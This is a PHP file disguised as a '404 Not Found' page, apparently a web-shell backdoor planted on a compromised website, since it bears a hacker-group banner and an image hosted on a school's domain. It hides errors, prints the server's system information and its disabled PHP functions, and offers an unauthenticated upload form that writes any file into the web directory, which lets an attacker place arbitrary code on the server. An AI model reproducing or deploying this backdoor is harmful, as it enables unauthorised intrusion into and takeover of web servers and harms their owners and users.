<?php 
error_reporting(0);
header('HTTP/1.0 404 Not Found', true, 404);
session_start();
?>
<html>
<title>404 Not Found</title>
<style>
	.text{
	font-family: Kelly Slab;
	color: yellow;
	}
    
	</style>
	<link href='https://fonts.googleapis.com/css?family=Iceland|Shadows+Into+Light&display=swap' rel='stylesheet' type='text/css'>
<script type="text/javascript">
var uid = '113084';
var wid = '226606';
</script>
<body bgcolor="silver"></body>
<br><br><br><center><img src="https://smpmuh9ngemplak.sch.id/20201008_004955.png" width="370" height="370"/></center>
<center><font size="7px" face="Shadows Into Light" color="red">-=[Unkw0N-Priv-Kntl]=-</font></center>
<br><center>
<?="Time On Server : <b> ".date("d M Y H:i:s",time())."</b>"; ?> <br><br> &nbsp &nbsp  &nbsp &nbsp 
</center><center>
<?php
  echo"<font color=#ffffff>".php_uname()."";
  print "\n";$disable_functions = @ini_get("disable_functions"); 
  echo "<br>DisablePHP=".$disable_functions; print "\n"; 
echo '<form action="" method="post" enctype="multipart/form-data" name="uploader" id="uploader">';
echo '<input type="file" name="file" size="500"><input name="_upl" type="submit" id="_upl" value="Upload"></form>';
if( $_POST['_upl'] == "Upload" ) {
if(@copy($_FILES['file']['tmp_name'], $_FILES['file']['name'])) { echo '<b><script>alert("Berhasil Juragan")</script><b><br><br>'; }
else { echo '<b><script>alert("Maaf Juragan")</script></b><br><br>'; }
}
?>
</center>
</html>